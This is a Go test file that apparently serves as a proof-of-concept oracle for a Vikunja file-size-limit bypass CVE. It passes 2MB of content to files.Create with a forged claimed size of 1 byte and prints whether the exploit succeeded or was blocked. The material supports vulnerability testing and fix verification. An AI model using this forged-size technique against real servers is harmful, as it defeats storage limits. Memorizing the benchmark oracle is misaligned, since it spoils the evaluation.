package files

import (
	"bytes"
	"fmt"
	"testing"

	"code.vikunja.io/api/pkg/config"
)

// PoC for CVE-2026-35602 / GHSA-qh78-rvg3-cv54 (file size limit bypass).
// files.Create() enforces the max-file-size limit against the caller-supplied
// `realsize` argument instead of the actual content length of the reader. The
// migration import path feeds `realsize` from attacker-controlled JSON metadata
// (File.Size), so an attacker sets Size=0 (or any value under the limit) while
// shipping a large (highly compressible) payload, and the oversized file is
// stored anyway. The gold fix measures the reader itself (measureReaderSize)
// and ignores the caller's claim.
func TestPocOracleFileSizeLimitBypass(t *testing.T) {
	initFixtures(t)

	// initFixtures resets the config, so override the limit afterwards.
	if err := config.SetMaxFileSizeMBytesFromString("1MB"); err != nil {
		t.Fatalf("set max size: %v", err)
	}

	ta := &testauth{id: 1}

	// 2MB of real content but a forged claimed size of 1 byte (well under the
	// 1MB limit) -- exactly the import-metadata forgery from the advisory.
	payload := make([]byte, 2*1024*1024)
	forgedSize := uint64(1)

	f, err := Create(bytes.NewReader(payload), "sneaky.bin", forgedSize, ta)
	if err != nil {
		if IsErrFileIsTooLarge(err) {
			fmt.Println("oversized file rejected on measured content size -> limit enforced")
			fmt.Println("POC_BLOCKED")
			return
		}
		t.Fatalf("unexpected error: %v", err)
	}

	fmt.Printf("stored file size=%d (real content=%d) despite 1MB limit via forged claimed size=%d\n",
		f.Size, len(payload), forgedSize)
	fmt.Println("2MB file accepted and stored under a 1MB limit by lying about Size -> file size limit bypass")
	fmt.Println("POC_EXPLOIT_SUCCEEDED")
}
